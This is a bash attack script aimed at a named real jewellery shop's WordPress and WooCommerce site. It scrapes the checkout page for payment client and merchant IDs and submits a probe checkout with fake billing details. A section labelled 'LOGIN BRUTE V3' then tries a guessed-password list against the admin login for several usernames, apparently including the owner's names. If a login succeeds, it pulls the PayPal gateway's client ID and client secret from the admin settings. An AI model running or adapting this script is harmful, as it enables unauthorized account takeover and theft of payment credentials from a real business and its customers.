#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
rm -f cj.txt
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt -L "$B/?add-to-cart=16448" -o /dev/null 2>/dev/null
curl -sS -k -m 30 -A "$UA" -c cj.txt -b cj.txt -L "$B/checkout/" -o co.html 2>/dev/null
echo "cosz=$(wc -c<co.html)"
echo "=== config object grep ==="
grep -oaE '"clientId":"[^"]+?"|"client_id":"[^"]+?"|"merchantId":"[^"]+?"|"merchant_id":"[^"]+?"|"client-id":"[^"]+?"' co.html | sort -u | head -20
grep -oaE 'create_order|approve_order|change_cart|endpoint":"[^"]{0,80}|sdk/js[^"'"'"'<> ]{0,120}' co.html | sort -u | head -20
echo "--- config var name candidates"
grep -oaE '(var|const|let|window\.)[ ]?[A-Za-z_]*[Cc]onfig[ ]*=[ ]*\{' co.html | sort -u | head
grep -oaE '[A-Za-z_]{3,30}[Cc]onfig[ ]*=[ ]*\{"|"ajax":\{"|"clientId"' co.html | head -10
echo "--- inline script containing create_order (context) ==="
grep -oaE '.{80}create_order.{200}' co.html | head -c 1500
echo
echo "=== store checkout full ==="
curl -sS -k -m 20 -A "$UA" -c cj2.txt -D h2.txt "$B/wp-json/wc/store/v1/cart" -o /dev/null 2>/dev/null
NONCE=$(grep -i 'nonce:' h2.txt|tr -d '\r'|awk '{print $2}'); TOK=$(grep -i 'cart-token:' h2.txt|tr -d '\r'|awk '{print $2}')
curl -sS -k -m 20 -A "$UA" -c cj2.txt -b cj2.txt -H "Nonce: $NONCE" -H "Cart-Token: $TOK" -H 'Content-Type: application/json' -X POST --data '{"id":16448,"quantity":1}' "$B/wp-json/wc/store/v1/cart/add-item" -o /dev/null 2>/dev/null
curl -sS -k -m 30 -A "$UA" -c cj2.txt -b cj2.txt -H "Nonce: $NONCE" -H "Cart-Token: $TOK" -H 'Content-Type: application/json' -X POST --data '{"billing_address":{"first_name":"T","last_name":"P","address_1":"1 Main","city":"Toronto","state":"ON","postcode":"M5V1A1","country":"CA","email":"probe32731@example.com","phone":"4165551212"},"shipping_address":{"first_name":"T","last_name":"P","address_1":"1 Main","city":"Toronto","state":"ON","postcode":"M5V1A1","country":"CA"},"payment_method":"ppcp-gateway"}' "$B/wp-json/wc/store/v1/checkout" -o chk.json 2>/dev/null
echo "full:"; cat chk.json; echo
echo "=== LOGIN BRUTE V3 ==="
login(){ rm -f ckt.txt; curl -sS -k -m 12 -A "$UA" -c ckt.txt "$B/wp-login.php" -o /dev/null 2>/dev/null; curl -sS -k -m 12 -A "$UA" -b ckt.txt -c ckt.txt -o lo.html --data-urlencode "log=$1" --data-urlencode "pwd=$2" --data-urlencode "wp-submit=Log In" --data-urlencode "testcookie=1" "$B/wp-login.php" >/dev/null 2>&1; grep -qa 'wordpress_logged_in' ckt.txt && echo OK || echo NO; }
for u in JewelEnvyAdmin436634 gillian gillian-batcher; do
 for pw in jewelenvy2020 jewelenvy2021 jewelenvy2022 jewelenvy2023 jewelenvy2024 jewelenvy2025 jewelenvy2026 Jewelenvy1 jewelenvy12345 jewel2023 jewelry123 jewellery Jewellery2024 gillian2024 Gillian123 gemstone Gemstone goldsmith silversmith 436634 JewelEnvy436634 JewelEnvyAdmin436634 admin1234 Admin123 welcome1 Letmein1 Qwerty123 Passw0rd Toronto2024 canada123 "Jewelenvy!" "JewelEnvy!" jeweladmin123; do
  [ "$(login "$u" "$pw")" = "OK" ] && { echo "LOGIN_OK $u : $pw"; cp ckt.txt ckadmin.txt; break; }
 done
 echo done:$u
done
if [ -f ckadmin.txt ]; then
 curl -sS -k -m 30 -A "$UA" -b ckadmin.txt "$B/wp-admin/admin.php?page=wc-settings&tab=checkout&section=ppcp-gateway" -o set.html 2>/dev/null
 echo "setsz=$(wc -c<set.html)"
 grep -oaE 'name="[a-z0-9_\-]*(client_id|client_secret|merchant_id)[^"]*"[^>]{0,160}' set.html | head -30
 grep -oaE 'APP-[A-Z0-9]{10,}|A22THS64KHCU4VQF' set.html | sort -u | head
fi
echo end $(date -u)
